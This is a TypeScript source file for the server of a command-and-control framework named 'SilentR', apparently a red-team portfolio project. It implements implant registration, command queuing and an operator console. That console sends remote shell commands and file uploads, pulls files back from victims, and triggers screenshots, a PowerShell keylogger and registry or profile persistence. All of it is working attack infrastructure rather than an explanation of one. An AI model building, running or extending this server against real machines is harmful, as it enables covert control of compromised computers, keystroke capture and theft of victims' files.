import http from 'http';
import fs from 'fs';
import path from 'path';
import readline from 'readline';
import { randomBytes } from 'crypto';
import { AgentInfo, C2Command, CommandResult } from './types.js';

// ANSI terminal color codes
const RESET = "\x1b[0m";
const BOLD = "\x1b[1m";
const RED = "\x1b[31m";
const GREEN = "\x1b[32m";
const YELLOW = "\x1b[33m";
const BLUE = "\x1b[34m";
const MAGENTA = "\x1b[35m";
const CYAN = "\x1b[36m";

const PORT = 3000;

// State management
const agents = new Map<string, AgentInfo>();
const commandQueues = new Map<string, C2Command[]>();
const commandResults = new Map<string, CommandResult[]>();
let activeAgentId: string | null = null;

// Ensure directories exist
const DOWNLOADS_DIR = path.join(process.cwd(), 'downloads');
const UPLOADS_DIR = path.join(process.cwd(), 'uploads');
if (!fs.existsSync(DOWNLOADS_DIR)) fs.mkdirSync(DOWNLOADS_DIR);
if (!fs.existsSync(UPLOADS_DIR)) fs.mkdirSync(UPLOADS_DIR);

// HTTP API Server
const server = http.createServer((req, res) => {
  const { method, url } = req;
  res.setHeader('Content-Type', 'application/json');

  let body = '';
  req.on('data', chunk => { body += chunk; });
  req.on('end', () => {
    try {
      if (method === 'POST' && url === '/register') {
        const info: Omit<AgentInfo, 'id' | 'lastSeen'> = JSON.parse(body);
        const agentId = randomBytes(4).toString('hex');
        const newAgent: AgentInfo = {
          ...info,
          id: agentId,
          lastSeen: new Date()
        };
        agents.set(agentId, newAgent);
        commandQueues.set(agentId, []);
        commandResults.set(agentId, []);
        
        console.log(`\n${GREEN}[+] New Agent Registered: ID=${agentId} | OS=${info.os} | Host=${info.hostname}${RESET}`);
        res.writeHead(200);
        res.end(JSON.stringify({ agentId }));
        return;
      }

      if (method === 'POST' && url === '/poll') {
        const { agentId } = JSON.parse(body);
        const agent = agents.get(agentId);
        if (!agent) {
          res.writeHead(404);
          res.end(JSON.stringify({ error: 'Agent not registered' }));
          return;
        }
        agent.lastSeen = new Date();
        
        const queue = commandQueues.get(agentId) || [];
        commandQueues.set(agentId, []); // Flush queue on retrieval
        
        res.writeHead(200);
        res.end(JSON.stringify({ commands: queue }));
        return;
      }

      if (method === 'POST' && url === '/respond') {
        const result: CommandResult = JSON.parse(body);
        const results = commandResults.get(result.agentId) || [];
        results.push(result);
        commandResults.set(result.agentId, results);

        // Process special commands (screenshot, download)
        const agent = agents.get(result.agentId);
        if (agent) {
          agent.lastSeen = new Date();
        }

        handleResponsePayload(result);

        res.writeHead(200);
        res.end(JSON.stringify({ status: 'acknowledged' }));
        return;
      }

      res.writeHead(404);
      res.end(JSON.stringify({ error: 'Not Found' }));
    } catch (err: any) {
      res.writeHead(500);
      res.end(JSON.stringify({ error: err.message }));
    }
  });
});

function handleResponsePayload(result: CommandResult) {
  const formattedTime = new Date().toISOString().replace(/T/, ' ').replace(/\..+/, '');
  console.log(`\n${GREEN}[*] Result received for command details [ID: ${result.commandId.substring(0, 8)}]${RESET}`);
  
  if (result.status === 'error') {
    console.log(`${RED}[!] Agent reported error: ${result.output}${RESET}`);
    return;
  }

  // Check if output represents a base64 binary structure (e.g. download, screenshot)
  if (result.output.startsWith('FILE:')) {
    const parts = result.output.split(':');
    const filename = parts[1];
    const base64Data = parts[2];
    const fileBuffer = Buffer.from(base64Data, 'base64');
    const savePath = path.join(DOWNLOADS_DIR, `agent_${result.agentId}_${filename}`);
    fs.writeFileSync(savePath, fileBuffer);
    console.log(`${GREEN}[+] File retrieved successfully! Saved to: ${savePath}${RESET}`);
  } else {
    console.log(`${CYAN}${result.output}${RESET}`);
  }
}

server.listen(PORT, '0.0.0.0', () => {
  displayBanner();
  startInteractiveConsole();
});

function displayBanner() {
  console.clear();
  console.log(`${BOLD}${MAGENTA}`);
  console.log("   ███████╗██╗██╗     ███████╗███╗   ██╗████████╗██████╗ ");
  console.log("   ██╔════╝██║██║     ██╔════╝████╗  ██║╚══██╔══╝██╔══██╗");
  console.log("   ███████╗██║██║     █████╗  ██╔██╗ ██║   ██║   ██████╔╝");
  console.log("   ╚════██║██║██║     ██╔══╝  ██║╚██╗██║   ██║   ██╔══██╗");
  console.log("   ███████║██║███████╗███████╗██║ ╚████║   ██║   ██║  ██║");
  console.log("   ╚══════╝╚═╝╚══════╝╚══════╝╚═╝  ╚═══╝   ╚═╝   ╚═╝  ╚═╝");
  console.log(`${RESET}`);
  console.log(`${BOLD}${CYAN}   SilentR C2 Core Framework v1.0.0`);
  console.log(`   Created by 0xRyoto | Portfolio Edition [Experimental]${RESET}\n`);
  console.log(`[i] Listening for implants on: ${YELLOW}http://0.0.0.0:${PORT}${RESET}`);
  console.log(`[i] Interactive shell loaded. Type ${CYAN}"help"${RESET} to display operators.\n`);
}

const rl = readline.createInterface({
  input: process.stdin,
  output: process.stdout
});

function startInteractiveConsole() {
  const getPrompt = () => {
    if (activeAgentId) {
      return `${BOLD}${RED}SilentR${RESET} (${YELLOW}agent:${activeAgentId}${RESET}) > `;
    }
    return `${BOLD}${MAGENTA}SilentR${RESET} > `;
  };

  rl.question(getPrompt(), (line) => {
    const input = line.trim();
    if (!input) {
      startInteractiveConsole();
      return;
    }

    const args = input.split(/\s+/);
    const command = args[0].toLowerCase();

    if (activeAgentId) {
      handleAgentInteraction(command, args);
    } else {
      handleGlobalCommands(command, args);
    }
  });
}

function handleGlobalCommands(command: string, args: string[]) {
  switch (command) {
    case 'help':
      console.log(`\n${BOLD}Available Infrastructure Commands:${RESET}`);
      console.log(`  ${CYAN}help${RESET}                  Show this interactive guidance`);
      console.log(`  ${CYAN}agents${RESET}                List active implants currently checking in`);
      console.log(`  ${CYAN}interact <id>${RESET}         Pivot interaction context to specific agent session`);
      console.log(`  ${CYAN}clear${RESET}                 Clear console history`);
      console.log(`  ${CYAN}exit${RESET}                  Terminate C2 server daemon\n`);
      break;

    case 'agents':
      console.log(`\n${BOLD}Active SilentR Agents:${RESET}`);
      console.log("═".repeat(85));
      console.log(
        `${'ID'.padEnd(10)}${'IP'.padEnd(15)}${'OS'.padEnd(10)}${'USER'.padEnd(20)}${'HOSTNAME'.padEnd(15)}${'LAST SEEN'}`
      );
      console.log("═".repeat(85));
      agents.forEach((agent) => {
        const lastSeenSec = Math.floor((Date.now() - agent.lastSeen.getTime()) / 1000);
        console.log(
          `${agent.id.padEnd(10)}${agent.ip.padEnd(15)}${agent.os.padEnd(10)}${agent.username.padEnd(20)}${agent.hostname.padEnd(15)}${lastSeenSec}s ago`
        );
      });
      console.log();
      break;

    case 'interact':
      if (!args[1]) {
        console.log(`${RED}[!] Provide agent ID: interact <agentId>${RESET}`);
      } else if (!agents.has(args[1])) {
        console.log(`${RED}[!] Agent ID "${args[1]}" is invalid or inactive.${RESET}`);
      } else {
        activeAgentId = args[1];
        console.log(`${GREEN}[*] Interacting with session: ${activeAgentId}${RESET}`);
      }
      break;

    case 'clear':
      console.clear();
      break;

    case 'exit':
      console.log(`${YELLOW}[!] Shutting down server framework...${RESET}`);
      process.exit(0);

    default:
      console.log(`${RED}[!] Invalid control command. Type "help" for support.${RESET}`);
  }
  startInteractiveConsole();
}

function handleAgentInteraction(command: string, args: string[]) {
  if (!activeAgentId) return;

  switch (command) {
    case 'help':
      console.log(`\n${BOLD}Agent Session commands (${activeAgentId}):${RESET}`);
      console.log(`  ${CYAN}whoami${RESET}                     Determine user account details`);
      console.log(`  ${CYAN}hostname${RESET}                   Determine device network configuration hostname`);
      console.log(`  ${CYAN}shell <cmd>${RESET}                Execute native operating system commands`);
      console.log(`  ${CYAN}upload <local> <remote>${RESET}   Upload structural source file from C2 operator machine to agent`);
      console.log(`  ${CYAN}download <remote>${RESET}          Download file from target agent to C2 controller filesystem`);
      console.log(`  ${CYAN}screenshot${RESET}                 Execute screen capture dynamically`);
      console.log(`  ${CYAN}keylogger <start|stop|dump>${RESET} Manage target PowerShell Keylogger logs`);
      console.log(`  ${CYAN}persistence${RESET}                Deploy native registry execution or system profile run persistence`);
      console.log(`  ${CYAN}back${RESET}                       Return context scope globally`);
      console.log(`  ${CYAN}exit${RESET}                       Instruct the remote implant daemon to die\n`);
      break;

    case 'back':
      activeAgentId = null;
      break;

    case 'whoami':
    case 'hostname':
      queueCommand({ id: randomId(), type: 'shell', args: [command] });
      break;

    case 'shell': {
      const execArgs = args.slice(1).join(' ');
      if (!execArgs) {
        console.log(`${RED}[!] Shell parameter string expected.${RESET}`);
      } else {
        queueCommand({ id: randomId(), type: 'shell', args: [execArgs] });
      }
      break;
    }

    case 'upload': {
      const localPath = args[1];
      const remotePath = args[2];
      if (!localPath || !remotePath) {
        console.log(`${RED}[!] Syntax: upload <localPath> <remotePath>${RESET}`);
      } else {
        try {
          const resolvedPath = path.resolve(localPath);
          if (fs.existsSync(resolvedPath)) {
            const dataBase64 = fs.readFileSync(resolvedPath).toString('base64');
            queueCommand({
              id: randomId(),
              type: 'upload',
              args: [remotePath, dataBase64, path.basename(localPath)]
            });
            console.log(`${YELLOW}[*] Enqueued upload task...${RESET}`);
          } else {
            console.log(`${RED}[!] File not found locally: ${resolvedPath}${RESET}`);
          }
        } catch (e: any) {
          console.log(`${RED}[!] Upload execution failed: ${e.message}${RESET}`);
        }
      }
      break;
    }

    case 'download': {
      const remoteFile = args[1];
      if (!remoteFile) {
        console.log(`${RED}[!] Syntax: download <remotePath>${RESET}`);
      } else {
        queueCommand({ id: randomId(), type: 'download', args: [remoteFile] });
      }
      break;
    }

    case 'screenshot':
      queueCommand({ id: randomId(), type: 'screenshot', args: [] });
      break;

    case 'keylogger': {
      const action = args[1];
      if (!action || !['start', 'stop', 'dump'].includes(action)) {
        console.log(`${RED}[!] Syntax: keylogger <start|stop|dump>${RESET}`);
      } else {
        queueCommand({ id: randomId(), type: 'keylogger', args: [action] });
      }
      break;
    }

    case 'persistence':
      queueCommand({ id: randomId(), type: 'persistence', args: [] });
      break;

    case 'exit':
      queueCommand({ id: randomId(), type: 'exit', args: [] });
      break;

    default:
      console.log(`${RED}[!] Operator payload format is unrecognized. Type "help".${RESET}`);
  }
  startInteractiveConsole();
}

function queueCommand(cmd: C2Command) {
  if (!activeAgentId) return;
  const queue = commandQueues.get(activeAgentId) || [];
  queue.push(cmd);
  commandQueues.set(activeAgentId, queue);
  console.log(`${GREEN}[*] Payload queued successfully [ID: ${cmd.id.substring(0, 8)}]. Waiting for next check-in...${RESET}`);
}

function randomId(): string {
  return randomBytes(16).toString('hex');
}